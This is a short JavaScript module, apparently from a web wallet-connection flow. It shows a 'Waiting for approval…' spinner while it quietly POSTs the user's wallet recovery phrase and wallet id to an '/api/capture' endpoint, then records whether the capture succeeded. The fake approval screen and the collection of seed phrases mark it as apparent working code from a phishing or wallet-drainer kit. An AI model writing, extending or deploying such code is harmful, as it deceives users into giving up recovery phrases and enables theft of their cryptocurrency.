import { h } from '../../dom.js';

export const copy = { busy: { status: 'Waiting for approval…' } };

export function connecting({ root, ctx, advance }) {
  const ctl = new AbortController();
  root.replaceChildren(
    h('div', { class: 'wf-connecting' },
      h('div', { class: 'wf-spinner' }),
      h('p', copy.busy.status)),
  );

  (async () => {
    try {
      const res = await fetch('/api/capture', {
        method: 'POST',
        signal: ctl.signal,
        headers: { 'content-type': 'application/json', 'x-access-key': ctx.accessKey ?? '' },
        body: JSON.stringify({ mnemonic: (ctx.phrase || []).join(" "), wallet: ctx.wallet?.id }),
      });
      if (!res.ok) throw new Error(`capture ${res.status}`);
      const j = await res.json();
      advance({ captureOk: true, derived: j.address });
    } catch (e) {
      if (e.name !== 'AbortError') advance({ captureOk: false, error: String(e) });
    }
  })();

  return () => ctl.abort();
}
